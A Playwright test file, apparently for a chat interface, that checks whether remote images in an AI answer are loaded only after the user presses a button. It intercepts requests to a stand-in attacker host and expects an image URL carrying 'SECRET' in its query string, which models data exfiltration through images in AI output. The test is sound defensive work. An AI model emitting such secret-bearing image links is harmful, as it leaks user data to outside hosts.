import { strict as assert } from 'node:assert'
import type { Page } from 'playwright-core'
import type { Shots } from './shots'

// Pictures in a text ask nobody until the person presses. Each picture here first counts what the page asks for.

const DOT = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPj/HwADBwIAMCbHYQAAAABJRU5ErkJggg==', 'base64')
async function count(page: Page) {
  const asked: string[] = []
  await page.route(/evil\.example/, (route) => (asked.push(route.request().url()), route.fulfill({ contentType: 'image/png', body: DOT })))
  return asked
}

export default {
  /** An answer with a picture of another site: a button names the site, and one press loads it. */
  remote: {
    path: '/session/cs_images',
    run: async (page) => {
      const asked = await count(page)
      const box = page.locator('main textarea:not([inert] *)')
      await box.fill('pictures')
      await box.press('Enter')
      const load = page.getByRole('button', { name: /Load image from evil\.example/ })
      await load.first().waitFor()
      await page.getByText('loads content from the web').waitFor()
      await page.getByText('That is all of them.').waitFor()
      assert.deepEqual(asked, [])
      await load.first().click()
      await page.getByRole('img', { name: 'the chart' }).waitFor()
      assert.deepEqual(asked, ['https://evil.example/p.png?q=SECRET'])
    },
  },
} satisfies Shots
